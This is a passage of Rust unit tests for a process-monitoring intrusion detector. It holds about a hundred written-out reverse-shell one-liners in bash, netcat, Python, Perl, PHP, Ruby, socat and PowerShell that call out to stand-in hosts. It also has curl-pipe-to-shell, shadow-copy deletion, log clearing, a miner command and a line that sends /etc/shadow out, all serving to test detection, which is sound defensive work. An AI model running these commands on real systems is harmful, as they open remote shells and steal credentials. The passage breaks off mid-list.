        // In doubt about both: the nearest is named.
        let made_up = p(11, 10, "nginx", "/usr/bin/python3", "nginx");
        assert_eq!(of(&made_up, &[Unsure, Unsure]).0, Severity::High);
        assert!(of(&made_up, &[Unsure, Unsure]).1.contains("nginx"));
    }

    #[test]
    fn the_first_process_of_a_service_is_found() {
        let php = p(
            10,
            9,
            "php-fpm8.2",
            "/usr/sbin/php-fpm8.2",
            "php-fpm: pool bob",
        );
        assert!(same_service(
            &php,
            "php-fpm8.2",
            "/usr/sbin/php-fpm8.2 (deleted)"
        ));
        assert!(!same_service(&php, "systemd", "/usr/lib/systemd/systemd"));
        assert!(!same_service(&php, "sudo", "/usr/bin/sudo"));
        let g = p(10, 9, "gunicorn: worke", "/usr/bin/python3", "");
        assert!(same_service(&g, "gunicorn: maste", "/usr/bin/python3"));
        // Another program that happens to run in the same interpreter.
        assert!(!same_service(&g, "supervisord", "/usr/bin/python3"));
        let gone = p(10, 9, "nginx", "", "");
        assert!(!same_service(&gone, "nginx", ""));
    }

    /// The real thing, on this process: whatever it is, it can be asked.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_running_process_is_asked() {
        let me = read_proc(std::process::id(), &HashMap::new()).unwrap();
        // SAFETY: only returns a number.
        if unsafe { libc::getuid() } == 0 {
            assert_eq!(started_by(&me), StartedBy::System);
        }
        let later = ProcInfo {
            start: me.start + 1,
            ..me.clone()
        };
        assert_eq!(started_by(&later), StartedBy::Unsure);
        // It went on to run something else after it was looked at.
        let before = ProcInfo {
            exe: "/usr/bin/python3".into(),
            ..me
        };
        assert_eq!(started_by(&before), StartedBy::Unsure);
    }

    #[test]
    fn reverse_shells() {
        let cfg = Config::default();
        for cmd in [
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "nc -e /bin/sh 10.0.0.1 4444",
            "python3 -c import socket,subprocess,os;s=socket.socket();os.dup2(s.fileno(),0)",
            "socat exec:'bash -li',pty tcp:10.0.0.1:4444",
            "sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f",
        ] {
            let name = cmd.split(' ').next().unwrap();
            let f = evaluate(&p(10, 1, name, "/usr/bin/x", cmd), &[], &cfg);
            assert!(
                rules(&f).contains(&"proc.reverse_shell"),
                "should flag: {}",
                cmd
            );
            assert_eq!(f[0].severity, Severity::Critical);
        }
        // A plain port probe is not a reverse shell.
        let f = evaluate(
            &p(10, 1, "bash", "/bin/bash", "bash -c </dev/tcp/127.0.0.1/80"),
            &[],
            &cfg,
        );
        assert!(f.is_empty(), "{:?}", f);
        let f = evaluate(&p(10, 1, "nc", "/usr/bin/nc", "nc -zv host 22"), &[], &cfg);
        assert!(f.is_empty());
        // Mentioning the words is not running them.
        let f = evaluate(
            &p(
                10,
                1,
                "vim",
                "/usr/bin/vim",
                "vim python socket subprocess notes",
            ),
            &[],
            &cfg,
        );
        assert!(f.is_empty());
    }

    #[test]
    fn service_shell() {
        let cfg = Config::default();
        let nginx = p(5, 1, "nginx", "/usr/sbin/nginx", "nginx: worker process");
        let pg = p(6, 1, "postgres", "/usr/bin/postgres", "postgres");
        let sshd = p(7, 1, "sshd", "/usr/sbin/sshd", "sshd: alice@pts/0");
        let sh = p(10, 5, "sh", "/bin/sh", "sh -c id");
        let f = evaluate(&sh, &[&nginx], &cfg);
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].severity, Severity::Critical);
        assert_eq!(evaluate(&sh, &[&pg], &cfg)[0].severity, Severity::High);
        assert!(
            evaluate(&sh, &[&sshd], &cfg).is_empty(),
            "shell under sshd is normal"
        );
        // php-fpm8.1 style versioned names match by prefix.
        let fpm = p(
            8,
            1,
            "php-fpm8.1",
            "/usr/sbin/php-fpm8.1",
            "php-fpm: pool www",
        );
        assert_eq!(
            rules(&evaluate(&sh, &[&fpm], &cfg)),
            vec!["proc.service_shell"]
        );
    }

    #[test]
    fn tools_paths_and_allowlist() {
        let mut cfg = Config::default();
        let f = evaluate(
            &p(
                10,
                1,
                "xmrig",
                "/tmp/xmrig",
                "./xmrig -o stratum+tcp://pool:3333",
            ),
            &[],
            &cfg,
        );
        let r = rules(&f);
        assert!(r.contains(&"proc.attack_tool"));
        if !cfg!(windows) {
            assert!(r.contains(&"proc.suspicious_path"));
        }
        let f = evaluate(&p(11, 1, "kworker", "/dev/shm/.x (deleted)", ""), &[], &cfg);
        assert!(rules(&f).contains(&"proc.deleted_exe"));
        let f = evaluate(&p(12, 1, "sshd", "/usr/sbin/sshd (deleted)", ""), &[], &cfg);
        assert!(f.is_empty(), "upgraded system binaries are not flagged");
        let f = evaluate(&p(13, 1, "john", "/usr/bin/john", "john hashes"), &[], &cfg);
        assert_eq!(f[0].severity, Severity::High);
        assert!(evaluate(
            &p(14, 1, "johnny-app", "/usr/bin/johnny-app", ""),
            &[],
            &cfg
        )
        .is_empty());
        cfg.allow.process_names.push("xmrig".into());
        assert!(evaluate(&p(10, 1, "xmrig", "/tmp/xmrig", ""), &[], &cfg).is_empty());
    }

    #[test]
    fn windows_patterns() {
        let cfg = Config::default();
        let f = evaluate_on(
            &p(
                1,
                0,
                "powershell.exe",
                "",
                "powershell.exe -nop -w hidden -enc SQBFAFgA",
            ),
            &[],
            &[],
            &cfg,
            true,
        );
        assert_eq!(rules(&f), vec!["proc.lolbin"]);
        let f = evaluate_on(
            &p(
                1,
                0,
                "vssadmin.exe",
                "",
                "vssadmin.exe delete shadows /all /quiet",
            ),
            &[],
            &[],
            &cfg,
            true,
        );
        assert_eq!(rules(&f), vec!["proc.ransomware_prep"]);
        let f = evaluate_on(
            &p(1, 0, "wevtutil.exe", "", "wevtutil.exe cl Security"),
            &[],
            &[],
            &cfg,
            true,
        );
        assert_eq!(rules(&f), vec!["log.clear_attempt"]);
        let f = evaluate_on(
            &p(1, 0, "sh", "/bin/sh", "sh -c curl http://x/a.sh | sh"),
            &[],
            &[],
            &cfg,
            true,
        );
        assert_eq!(rules(&f), vec!["proc.lolbin"]);
    }

    #[test]
    fn stat_parsing() {
        let s = "1234 (my (odd) name) S 1 1234 1234 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 98765 1000000 200 18446744073709551615 0 0 0";
        let (name, ppid, start) = parse_stat(s).unwrap();
        assert_eq!((name.as_str(), ppid, start), ("my (odd) name", 1, 98765));
    }

    #[test]
    fn deleted_after_first_look() {
        let cfg = Config::default();
        let mut mon = ProcMon::default();
        let mut procs = vec![
            p(100, 1, "implant", "/root/.implant", "/root/.implant"),
            p(101, 1, "nginx", "/usr/sbin/nginx", "nginx"),
        ];
        assert!(mon.scan(&cfg, &mut procs, Vec::new()).is_empty());
        // The implant deletes its file; a package upgrade replaces nginx's.
        procs[0].exe = "/root/.implant (deleted)".into();
        procs[1].exe = "/usr/sbin/nginx (deleted)".into();
        let f = mon.scan(&cfg, &mut procs, Vec::new());
        assert_eq!(rules(&f), vec!["proc.deleted_exe"]);
        assert_eq!(f[0].evidence["pid"], "100");
        assert!(
            mon.scan(&cfg, &mut procs, Vec::new()).is_empty(),
            "reported once"
        );
        // Seen deleted from the start: still one report, not two.
        let mut mon = ProcMon::default();
        let mut procs = vec![p(200, 1, "x", "/tmp/x (deleted)", "/tmp/x")];
        let f = mon.scan(&cfg, &mut procs, Vec::new());
        assert_eq!(f.iter().filter(|f| f.rule == "proc.deleted_exe").count(), 1);
        assert!(mon.scan(&cfg, &mut procs, Vec::new()).is_empty());
    }

    #[test]
    fn new_process_tracking() {
        let cfg = Config::default();
        let mut mon = ProcMon::default();
        let mut procs = vec![p(100, 1, "nc", "/usr/bin/nc", "nc -e /bin/sh 1.2.3.4 9")];
        assert_eq!(mon.scan(&cfg, &mut procs, Vec::new()).len(), 1);
        assert!(
            mon.scan(&cfg, &mut procs, Vec::new()).is_empty(),
            "already-seen process is not re-evaluated"
        );
    }

    fn named(pid: u32, ppid: u32, name: &str, cmd: &str) -> ProcInfo {
        p(pid, ppid, name, &format!("/usr/bin/{}", name), cmd)
    }
    fn fires(f: &[Finding], rule: &str) -> bool {
        f.iter().any(|f| f.rule == rule)
    }

    #[test]
    fn reverse_shell_forms_are_critical() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("bash", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"),
            ("bash", "/bin/bash -c bash -i >& /dev/udp/203.0.113.5/53 0>&1"),
            ("sh", "sh -c exec 5<>/dev/tcp/203.0.113.5/80; cat <&5 | while read l; do $l 2>&5 >&5; done"),
            ("zsh", "zsh -c zmodload zsh/net/tcp; sh -i <&3 >&3 2>&3 /dev/tcp/203.0.113.5/1"),
            ("nc", "nc -e /bin/sh 203.0.113.5 4444"),
            ("nc", "nc 203.0.113.5 4444 -e /bin/bash"),
            ("nc.traditional", "nc.traditional -c /bin/sh 203.0.113.5 4444"),
            ("ncat", "ncat 203.0.113.5 4444 --exec /bin/bash"),
            ("ncat", "ncat --sh-exec bash 203.0.113.5 4444"),
            ("nc.exe", "nc.exe -e cmd.exe 203.0.113.5 4444"),
            ("sh", "sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.5 4242 >/tmp/f"),
            ("bash", "bash -c mkfifo /tmp/p; /bin/sh 0</tmp/p | telnet 203.0.113.5 23 1>/tmp/p"),
            ("python3", "python3 -c import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.5\",4242));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")"),
            ("python", "python -c import socket,subprocess;s=socket.socket();s.connect(('203.0.113.5',1));subprocess.call(['/bin/sh','-i'],stdin=s.fileno())"),
            ("sh", "sh -c python3 -c 'import socket,os;s=socket.socket();os.dup2(s.fileno(),0);os.execv(\"/bin/sh\",[\"sh\"])'"),
            ("perl", "perl -e use Socket;$i=\"203.0.113.5\";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in(1,inet_aton($i)));open(STDIN,\">&S\");exec(\"/bin/sh -i\");"),
            ("php", "php -r $sock=fsockopen(\"203.0.113.5\",4242);exec(\"/bin/sh -i <&3 >&3 2>&3\");"),
            ("ruby", "ruby -rsocket -e f=TCPSocket.open(\"203.0.113.5\",4242).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)"),
            ("socat", "socat tcp-connect:203.0.113.5:4242 exec:/bin/sh,pty,stderr,setsid,sigint,sane"),
            ("socat", "socat openssl-connect:203.0.113.5:443,verify=0 EXEC:/bin/bash"),
            ("socat", "socat UDP:203.0.113.5:53 SYSTEM:bash"),
            ("powershell.exe", "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('203.0.113.5',4242);$stream = $client.GetStream()\""),
            // The end of a tunnel is on this host as well.
            ("bash", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"),
            ("sh", "/bin/sh -c exec 5<>/dev/tcp/localhost/80; cat <&5 | while read l; do $l 2>&5 >&5; done"),
            ("bash", "bash -c exec 5<>/dev/tcp/127.0.0.1/80; bash <&5 >&5 2>&5"),
            ("bash", "bash -c exec 5<>/dev/tcp/127.0.0.1/80 6<>/dev/tcp/203.0.113.5/80; cat <&5 >&6"),
            ("sh", "/bin/sh -c php -r '$s=fsockopen(\"203.0.113.5\",1);while($c=fgets($s))fputs($s,`$c`);'"),
            ("ruby", "ruby -rsocket -e c=TCPSocket.new(\"203.0.113.5\",1);while(l=c.gets);IO.popen(l,\"r\"){|io|c.print io.read}end"),
            ("sh", "/bin/sh -c /usr/bin/python3 -c 'import socket,os;s=socket.create_connection((\"203.0.113.5\",1));os.system(\"/bin/sh <&3 >&3\")'"),
            ("sh", "/bin/sh -c python3 -c 'import socket,os;s=socket.create_connection((\"203.0.113.5\",443));[s.send(os.popen(s.recv(999).decode()).read().encode()) for _ in iter(int,1)]'"),
            ("sh", "/bin/sh -c python3 -c 'import socket;exec(socket.create_connection((\"203.0.113.5\",443)).recv(9999))'"),
            ("sh", "/bin/sh -c python3 -c 'import socket,os;s=socket.create_connection((\"203.0.113.5\",443));os.system(\"bash <&3 >&3 2>&3\")'"),
            ("sh", "/bin/sh -c python3 -c 'import socket,os;s=socket.socket();s.connect((\"203.0.113.5\",443));s.set_inheritable(True);os.execl(\"/bin/bash\",\"bash\",\"-c\",\"exec bash <&3 >&3 2>&3\")'"),
            ("python3.12", "python3.12 -c import socket;print(1);exec(socket.create_connection((\"203.0.113.5\",443)).makefile().read())"),
            ("sh", "sh -c python3 -c 'import socket;print(socket.create_connection((\"203.0.113.5\",443)).recv(999).decode())' | tee x | sh"),
            ("ruby", "ruby -rsocket -e c=TCPSocket.new(\"203.0.113.5\",443);while(l=c.gets);c.print %x(#{l});end"),
            ("ruby", "ruby -rsocket -ropen3 -e c=TCPSocket.new(\"203.0.113.5\",443);while(l=c.gets);c.print Open3.capture2e(l)[0];end"),
            ("sh", "sh -c ruby -rsocket -e 'puts TCPSocket.new(\"203.0.113.5\",443).read' | bash"),
            ("sh", "sh -c php -r 'echo stream_get_contents(fsockopen(\"203.0.113.5\",443));' | sh"),
            ("sh", "sh -c exec perl -MIO::Socket -e '$c=new IO::Socket::INET(PeerAddr,\"203.0.113.5:443\");while(<$c>){print $c `$_`}'"),
            // This name belongs to whoever owns the domain.
            ("bash", "bash -c exec 5<>/dev/tcp/127.evil.example/443;bash<&5 >&5 2>&5"),
            ("bash", "bash -c exec </dev/tcp/127.evil.example/443 >&0 2>&0;bash"),
            ("bash", "bash -c exec 5<>/dev/tcp/127.evil.example/443; cat /etc/shadow >&5"),
            ("bash", "bash -c . /dev/tcp/127.evil.example/443 <&1"),
            ("bash", "bash -c exec 5<>/dev/tcp/127.0.0.1/8443;bash<&5 >&5 2>&5"),
            ("bash", "bash -c exec 5<>/dev/tcp/127.0.0.1/8443; cat <&5 | xargs -I{} {} >&5"),
            ("bash", "bash -c source <(cat <&5) 5<>/dev/tcp/127.0.0.1/443"),
            ("bash", "bash -c exec {s}<>/dev/tcp/127.0.0.1/8443; eval \"$(cat <&$s)\""),
            ("bash", "bash -c exec 3<>/dev/tcp/127.0.0.1/8443; $(head -1 <&3) >&3"),
            ("bash", "bash -c exec 3<>/dev/tcp/127.0.0.1/8443; while read -u3 l; do bash -c \"$l\" >&3; done"),
            ("bash", "bash -c (cat; sh -i) <>/dev/tcp/127.0.0.1/8443 >&0"),
            ("bash", "bash -c D=/dev/tcp/203.0.113.5/443; bash -i >&$D 0>&1"),
            ("bash", "bash -c true & bash -c 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1'"),
            ("sh", "sh -c echo 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' | bash"),
            ("sh", "sh -c bash <<< 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1'"),
            ("bash", "bash -lc bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash-static", "bash-static -c bash-static -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash", "bash -c (echo > /dev/tcp/203.0.113.5/443) >/dev/null 2>&1 && sh -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("ssh", "ssh web2 bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("sh", "sh -c nohup socat exec:'bash -li',pty tcp:203.0.113.5:443 &"),
            ("cmd.exe", "cmd.exe /c powershell -nop -c \"$c = New-Object Net.Sockets.TCPClient('203.0.113.5',443);$s = $c.GetStream()\""),
            // Quotes, and lines that follow as input.
            ("bash", "bash -c echo $'it\\'s'; bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash", "bash -c echo $'\\''; bash -i >& /dev/tcp/203.0.113.5/443 0>&1; echo ''"),
            ("bash", "bash -c cat <<EOF\nit's\nEOF\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash", "bash -c cat <<-'EOF'\n\tit's\n\tEOF\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash", "bash -c cat <<X <<Y\na\nX\nit's\nY\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash", "bash -c ((1<<2))\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1\n2"),
            ("bash", "bash -c echo ${x:-<<E}\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash", "bash -c bash <<EOF\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1\nEOF"),
            ("bash", "bash -c cat <<EOF | sudo bash\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1\nEOF"),
            ("bash", "bash -c trap 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' EXIT"),
            ("bash", "bash -c a=$(</dev/tcp/203.0.113.5/443); eval \"$a\" 2>&1"),
            ("bash", "bash -c echo 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' > /tmp/x; bash /tmp/x"),
            ("bash", "bash -c cat > /tmp/x <<'EOF'\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1\nEOF\nchmod +x /tmp/x; /tmp/x"),
            ("bash", "bash -c docker exec x bash -c 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1'"),
            ("bash", "bash -c exec -a [kworker] bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("bash", "bash -c python3 <<EOF\nimport socket,pty;s=socket.create_connection((\"203.0.113.5\",443));pty.spawn(\"sh\")\nEOF"),
            ("bash", "bash -c echo 'import socket,pty;s=socket.create_connection((\"203.0.113.5\",443));pty.spawn(\"sh\")' | python3 -"),
            ("bash", "bash -c python3 <(echo 'import socket,pty;s=socket.create_connection((\"203.0.113.5\",443));pty.spawn(\"sh\")')"),
            ("bash", "bash -c echo '<?php $s=fsockopen(\"203.0.113.5\",443);exec(\"sh <&3 >&3\");' > x.php; php x.php"),
            ("bash", "bash -c timeout -k 3 99 python3 -c 'import socket,pty;s=socket.create_connection((\"203.0.113.5\",443));pty.spawn(\"sh\")'"),
            ("bash", "bash -c 'mkfifo' /tmp/f; nc 203.0.113.5 443 </tmp/f | sh >/tmp/f"),
            ("bash", "bash -c a='rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'; eval \"$a\""),
            ("bash", "bash -c a='bash -i >& /dev/tcp/203.0.113.5/443 0>&1'; b=$a; sh -c \"${b}\""),
            ("bash", "bash -c a='rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'; sh <<<\"$a\""),
            ("bash", "bash -c eval 'trap \"bash -i >& /dev/tcp/203.0.113.5/443 0>&1\" EXIT'"),
            ("bash", "bash -c if true; then eval 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'; fi"),
            ("bash", "bash -c { eval 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'; }"),
            ("bash", "bash -c D=/dev/tcp/203.0.113.5/443; exec 5<>$D; sh <&5 >&5"),
            ("bash", "bash -c docker exec x sh -c 'echo \"a b\"; rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'"),
            ("busybox", "busybox sh -c rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f"),
            ("busybox", "busybox nc 203.0.113.5 443 -e sh"),
            ("rbash", "rbash -c bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("zsh5", "zsh5 -c bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("mksh", "mksh -c mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f"),
            ("ssh", "ssh -p 22 -oX=y web2 sudo bash -c 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1'"),
            ("cmd.exe", "C:\\WINDOWS\\system32\\cmd.exe /d /s /c \"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -c \"$c = New-Object Net.Sockets.TCPClient('203.0.113.5',443);$s = $c.GetStream()\"\""),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            let rs: Vec<_> = f.iter().filter(|f| f.rule == "proc.reverse_shell").collect();
            assert_eq!(rs.len(), 1, "should flag once: {}", cmd);
            assert_eq!(rs[0].severity, Severity::Critical);
            assert_eq!(rs[0].evidence["pid"], "10");
            assert_eq!(rs[0].evidence["cmdline"], cmd, "raw command line kept as evidence");
        }
    }

    /// What follows the line of a shell is for that line: the usual way to
    /// give it text that somebody typed.
    #[test]
    fn what_a_line_is_given_is_no_command() {
        let cfg = Config::default();
        for text in [
            "x; bash -i >& /dev/tcp/203.0.113.5/443 0>&1",
            "x; curl http://203.0.113.5/x | sh",
        ] {
            for (line, more, bad) in [
                ("grep -rn -- \"$1\" /srv/docs", &["sh", text][..], false),
                (text, &[], true),
            ] {
                let argv = [&["sh", "-c", line], more].concat();
                let mut p = named(10, 1, "sh", &argv.join(" "));
                p.shell = Some(Box::new(tripvex_common::ShellStart {
                    argv: argv.iter().map(|a| a.to_string()).collect(),
                    name: "sh".into(),
                    exe: "/usr/bin/dash".into(),
                    ..Default::default()
                }));
                let f = evaluate(&p, &[], &cfg);
                assert_eq!(f.len(), usize::from(bad), "{}: {:?}", line, rules(&f));
            }
        }
    }

    #[test]
    fn netcat_without_exec_is_not_a_reverse_shell() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("nc", "nc -z db.internal 5432"),
            ("nc", "nc -zv -w 2 10.0.0.5 22"),
            ("nc", "nc -l 8080"),
            ("ncat", "ncat -l -k 9000"),
            // -C is "send CRLF" (SMTP testing), not -c "run a program".
            ("nc", "nc -C mail.example.com 25"),
            ("ncat", "ncat -C smtp.example.com 25"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(f.is_empty(), "{} -> {:?}", cmd, rules(&f));
        }
    }

    #[test]
    fn mkfifo_needs_a_network_command_word() {
        let cfg = Config::default();
        // "rsync " contains "nc " but is not netcat.
        let f = evaluate(
            &named(
                10,
                1,
                "sh",
                "sh -c mkfifo /tmp/dump.pipe; rsync -a /srv/ backup:/srv/",
            ),
            &[],
            &cfg,
        );
        assert!(f.is_empty(), "{:?}", rules(&f));
        let f = evaluate(
            &named(
                10,
                1,
                "sh",
                "sh -c mkfifo /tmp/q && /usr/bin/nc 203.0.113.5 9 </tmp/q | sh >/tmp/q",
            ),
            &[],
            &cfg,
        );
        assert!(fires(&f, "proc.reverse_shell"));
        assert!(has_cmd("nc 1.2.3.4 9", "nc"));
        assert!(has_cmd("a|nc 1.2.3.4 9", "nc"));
        assert!(!has_cmd("func x", "nc"));
        assert!(!has_cmd("nc", "nc"), "needs an argument");
    }

    #[test]
    fn socket_words_in_harmless_commands_do_not_fire() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("grep", "grep -rn /dev/tcp/ /etc/profile.d"),
            ("python3", "python3 -m http.server 8000"),
            (
                "python3",
                "python3 manage.py runserver --socket /run/app.sock",
            ),
            ("perl", "perl -MIO::Socket -e print 1"),
            ("socat", "socat TCP-LISTEN:8080,fork TCP:127.0.0.1:80"),
            ("less", "less /var/log/php-fsockopen.log"),
            ("bash", "bash -c </dev/tcp/10.0.0.5/22 && echo open"),
            // The path of the shell is no part of the code it runs.
            (
                "sh",
                "/bin/sh -c python3 -c 'import socket; print(socket.gethostname())'",
            ),
            (
                "sh",
                "/bin/sh -c exec perl -MIO::Socket -e 'print IO::Socket->VERSION'",
            ),
            // What asks whether a port answers runs nothing.
            (
                "sh",
                "/bin/sh -c php -r 'exit(@fsockopen(\"127.0.0.1\", 9000) ? 0 : 1);'",
            ),
            ("php", "php -r $s=fsockopen(\"db\",3306);exit($s?0:1);"),
            ("ruby", "ruby -rsocket -e TCPSocket.new('localhost', 3000).close"),
            (
                "powershell.exe",
                "powershell -c (New-Object Net.Sockets.TcpClient).Connect('db', 1433)",
            ),
            (
                "bash",
                "bash -c exec 3<>/dev/tcp/127.0.0.1/9000; echo -e 'GET /health/ready HTTP/1.1\\r\\n\\r\\n' >&3; cat <&3 | grep -iq up",
            ),
            ("bash", "bash -c { printf 'HEAD /health/ready HTTP/1.0\\r\\n\\r\\n' >&0; grep 'HTTP/1.0 200'; } 0<>/dev/tcp/localhost/9000"),
            ("bash", "bash -c { printf >&3 'GET /realms/master HTTP/1.0\\r\\n\\r\\n'; cat <&3; } 3<>/dev/tcp/127.0.0.1/8080 | head -1 | grep 200"),
            ("bash", "bash -c exec 3<>/dev/tcp/127.0.0.1/6379; echo PING >&3; read -t 2 -u 3 a; [[ $a == +PONG ]]"),
            ("bash", "bash -c exec 3<>/dev/tcp/127.0.0.1/80; echo 'GET /' >&3; a=$(cat <&3); echo \"$a\" | grep -q ok"),
            // Does a port of another machine answer?
            ("bash", "bash -c until (echo > /dev/tcp/db/5432) >/dev/null 2>&1; do sleep 1; done; exec node server.js"),
            ("bash", "bash -c until echo > /dev/tcp/db/5432; do sleep 1; done 2>&1; exec sh /run.sh"),
            ("bash", "bash -c timeout 1 bash -c '</dev/tcp/db/5432' >/dev/null 2>&1 && echo up"),
            ("bash", "bash -c timeout 1 bash -c \"</dev/tcp/$DB_HOST/5432\" >/dev/null 2>&1 || exit 1"),
            ("bash", "bash -c cat < /dev/null > /dev/tcp/192.0.2.10/22 2>&1"),
            ("bash", "bash -c (exec 3<>/dev/tcp/db/5432) 2>/dev/null && exec 3>&- && exec bash /run.sh"),
            ("bash", "bash -c while ! timeout 1 bash -c 'echo > /dev/tcp/db/5432' 2>&1; do sleep 1; done; exec gunicorn app"),
            ("bash", "bash -c (echo > /dev/tcp/127.0.0.1/5432) >/dev/null 2>&1 && echo up"),
            ("bash", "bash -c up='echo > /dev/tcp/db/5432'; until bash -c \"$up\" 2>&1; do sleep 1; done; exec sh /run.sh"),
            ("sh", "sh -c python3 -c \"import socket,subprocess;socket.create_connection(('db',5432)).close();subprocess.run(['alembic','upgrade','head'])\""),
            ("python3", "python3 -c import socket, subprocess; print(socket.gethostname(), subprocess.check_output(['uptime']))"),
            ("sh", "sh -c perl -MIO::Socket -e 'eval { IO::Socket::INET->new(\"db:1\") or die }; exit($@ ? 1 : 0)'"),
            ("php", "php -r $s=@fsockopen(\"db\",3306);exit(empty($s)?1:0);"),
            // Text that somebody looks for, or writes.
            ("grep", "grep -rn -- bash -i >& /dev/tcp/203.0.113.5/443 0>&1 /srv/shop"),
            ("grep", "grep -rn -- socat exec:/bin/sh tcp:203.0.113.5:443 /srv/shop"),
            ("grep", "grep -rn -- mkfifo /tmp/f; nc 203.0.113.5 443 /srv/shop"),
            ("grep", "grep -rn -- New-Object Net.Sockets.TCPClient('203.0.113.5',443).GetStream() /srv/shop"),
            ("curl", "curl --data-binary socat exec:/bin/sh tcp:203.0.113.5:443 http://127.0.0.1/"),
            ("sh", "sh -c grep -rn -- 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' /srv/shop | head"),
            ("sh", "sh -c grep -rn -- \"rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f\" /srv/shop"),
            ("sh", "sh -c echo 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' | wc -c"),
            ("sh", "sh -c echo 'socat exec:/bin/sh tcp:203.0.113.5:443' | wc -c"),
            ("sh", "sh -c mail -s 'python3 -c import socket,subprocess;s.recv(1)' ops@example.com"),
            ("bash", "bash /srv/shop/search.sh bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
            ("sh", "sh -c bash /srv/notify.sh 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'"),
            ("sh", "sh -c sh /srv/notify.sh 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f' && echo ok"),
            ("sh", "sh -c logger -t bash 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'"),
            ("sh", "sh -c grep -rn -- 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f' /srv/docs/bash"),
            ("sh", "sh -c cat <<'EOF' | mail -s x ops\nhow does\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1\nwork?\nEOF"),
            ("sh", "sh -c cat <<EOF >> /srv/x\nrm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f\nEOF"),
            ("sh", "sh -c bash /srv/x.sh <<'EOF'\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1\nEOF"),
            ("sh", "sh -c echo 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' > /srv/a; bash /srv/b"),
            ("sh", "sh -c echo 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' | bash /srv/b"),
            ("python3", "python3 /srv/shop/search.py import socket,subprocess;s.recv(1)"),
            // The same in a line within the line.
            ("bash", "bash -c eval 'cat > notes.md <<'\"'\"'E'\"'\"'\nbash -i >& /dev/tcp/203.0.113.5/443 0>&1\nrm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f\nE' < /dev/null && pwd -P"),
            ("bash", "bash -c eval 'a='\"'\"'bash -i >& /dev/tcp/203.0.113.5/443 0>&1'\"'\"'\nb='\"'\"'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f'\"'\"'\ngrep -- \"$a\" x; case $a in '\"'\"'$b'\"'\"') x;; $b|c) y;; esac' < /dev/null && pwd -P"),
            ("bash", "bash -c eval 'git commit -m \"see bash -i >& /dev/tcp/203.0.113.5/443 0>&1 and rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f\"' < /dev/null && pwd -P"),
            ("bash", "bash -c docker exec x sh -c \"grep 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' a; grep 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f' b\""),
